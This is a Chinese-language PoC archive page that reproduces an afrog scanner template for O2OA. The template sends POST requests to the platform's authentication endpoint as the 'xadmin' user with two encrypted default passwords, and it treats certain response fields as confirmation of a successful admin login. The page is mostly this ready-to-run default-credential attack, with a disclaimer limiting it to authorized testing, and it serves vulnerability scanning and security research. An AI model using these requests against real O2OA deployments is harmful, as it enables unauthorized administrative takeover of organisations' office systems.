---
title: 'o2oa-default-password: o2oa default password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: o2oa default password
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/o2oa-default-password.yaml
biupoc_url: https://poc.biu.life/ti/5pk--rA3I4casNPKGd_0oGmmnr3q4tQ81MFmD6Knr_rCg4dSnX3VpFGLq6CWAwQD1pFHfdttWQ
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/o2oa/o2oa-default-login.yaml
- https://github.com/wendell1224/O2OA-POC/blob/main/POC.md
- https://hub.docker.com/r/o2oa/o2server
- https://www.o2oa.net/cms/apicourse/320.html
- https://o2oa.gitbook.io/course/ping-tai-shi-shi/ping-tai-cun-chu-ku-pei-zhi
---

# o2oa-default-password: o2oa default password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5pk--rA3I4casNPKGd_0oGmmnr3q4tQ81MFmD6Knr_rCg4dSnX3VpFGLq6CWAwQD1pFHfdttWQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：o2oa default password
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

O2OA是一款开源免费的企业及团队办公平台，提供门户管理、流程管理、信息管理、数据管理四大平台,集工作汇报、项目协作、移动OA、文档分享、流程审批、数据协作等众多功能，满足企业各类管理和协作需求title=="O2OA"

## PoC

```yaml
id: o2oa-default-password

info:
  name: o2oa default password
  author: zan8in
  severity: high
  verified: true
  description: |-
    O2OA是一款开源免费的企业及团队办公平台，提供门户管理、流程管理、信息管理、数据管理四大平台,集工作汇报、项目协作、移动OA、文档分享、流程审批、数据协作等众多功能，满足企业各类管理和协作需求
    title=="O2OA"
  reference:
    - https://www.tenable.com/plugins/nessus/105245
  tags: o2oa,default-login
  created: 2023/06/24

rules:
  # o2oa@2022
  r0:
    request:
      method: POST
      path: /x_organization_assemble_authentication/jaxrs/authentication/captcha?v=7.3&lg6aq1g1
      headers:
        Content-Type: application/json; charset=UTF-8
        Cookie: x-token=anonymous
        Authorization: anonymous
      body: |
        {"credential":"xadmin","password":"Kn2Q3eM/KMmNrM287ju4ELXjA63+86QJOQ4mE6ASnn6mdUmp6K4gfarzQxGzl1VwFbskPkk5p34uCEbm4WDa9LYjB7e/GtFpSakHkb3HVc7EmZF9Reap/ci2Ern00lMJIl4/1RFYGNO1MYNJtEAfcG8NVpgG7FaFAm8Dbw+Tb9U=","isEncrypted":"y"}
    expression: response.status ==200 && response.body.bcontains(b'"employee":') && response.body.bcontains(b'"success"') && response.body.bcontains(b'"xadmin"')
  # o2oa@2023
  r1:
    request:
      method: POST
      path: /x_organization_assemble_authentication/jaxrs/authentication/captcha?v=7.3&lg6aq1g1
      headers:
        Content-Type: application/json; charset=UTF-8
        Cookie: x-token=anonymous
        Authorization: anonymous
      body: |
        {"credential":"xadmin","password":"gHWEGj1JLs4tb+keBei3vWNAePf9kqZ6dWDjx0D2J+FOl4nZqpL2aXcMHu0Hu1E/F04DIaw9z02BrRIzRyP/oLyx1x8gw9FbP20Aq8EhAFx9Nz6YbthdUhl7x+UZAalmk6FmsKnup3Yh1N/rTG11mOtfRZTIeGVHYz6iFfkiyI0=","isEncrypted":"y"}
    expression: response.status ==200 && response.body.bcontains(b'"employee":') && response.body.bcontains(b'"success"') && response.body.bcontains(b'"xadmin"')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_o2oa-default-password-o2oa-default-password.yaml`](../../pocs/2025/2025_o2oa-default-password-o2oa-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/o2oa-default-password.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/o2oa/o2oa-default-login.yaml
- https://github.com/wendell1224/O2OA-POC/blob/main/POC.md
- https://hub.docker.com/r/o2oa/o2server
- https://www.o2oa.net/cms/apicourse/320.html
- https://o2oa.gitbook.io/course/ping-tai-shi-shi/ping-tai-cun-chu-ku-pei-zhi
